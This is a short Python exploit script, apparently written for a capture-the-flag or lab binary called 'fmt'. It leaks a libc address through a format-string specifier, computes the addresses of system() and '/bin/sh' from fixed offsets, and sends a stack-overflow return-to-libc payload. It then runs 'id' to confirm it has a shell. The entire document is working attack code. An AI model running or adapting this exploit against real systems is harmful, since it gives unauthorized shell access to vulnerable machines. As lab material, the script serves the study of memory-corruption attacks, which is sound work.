#!/usr/bin/env python3
import os, pty, subprocess, re, sys, time, select

STDIN_OFF=0x2365a0; SYSTEM_OFF=0x53d20; BINSH_OFF=0x1cb167
RET=0x804901f

def rd(fd,t=0.8):
    out=b''; end=time.time()+t
    while time.time()<end:
        r,_,_=select.select([fd],[],[],0.05)
        if r:
            try: d=os.read(fd,4096)
            except OSError: break
            if not d: break
            out+=d
    return out

def run(k):
    m,s=pty.openpty()
    p=subprocess.Popen(['./fmt'],stdin=s,stdout=s,stderr=s,close_fds=True)
    os.close(s)
    o=rd(m,0.4); os.write(m,b'%2$p\n'); o+=rd(m,0.4)
    leak=int(re.search(rb'0x[0-9a-f]+',o).group(0),16)
    base=leak-STDIN_OFF; system=base+SYSTEM_OFF; binsh=base+BINSH_OFF
    pl=b'A'*112
    pl+=RET.to_bytes(4,'little')*k
    pl+=system.to_bytes(4,'little')+RET.to_bytes(4,'little')+binsh.to_bytes(4,'little')+b'\n'
    os.write(m,pl); after=rd(m,0.6)
    os.write(m,b'id\n'); after+=rd(m,0.9)
    os.write(m,b'echo M12345\n'); after+=rd(m,0.9)
    st=p.poll()
    print('k=%d base=%#x system=%#x binsh=%#x poll=%s'%(k,base,system,binsh,st))
    print('AFTER=%r'%after)
    try:p.kill()
    except:pass
    os.close(m)

for k in [int(x) for x in sys.argv[1:]] or [0]:
    run(k)
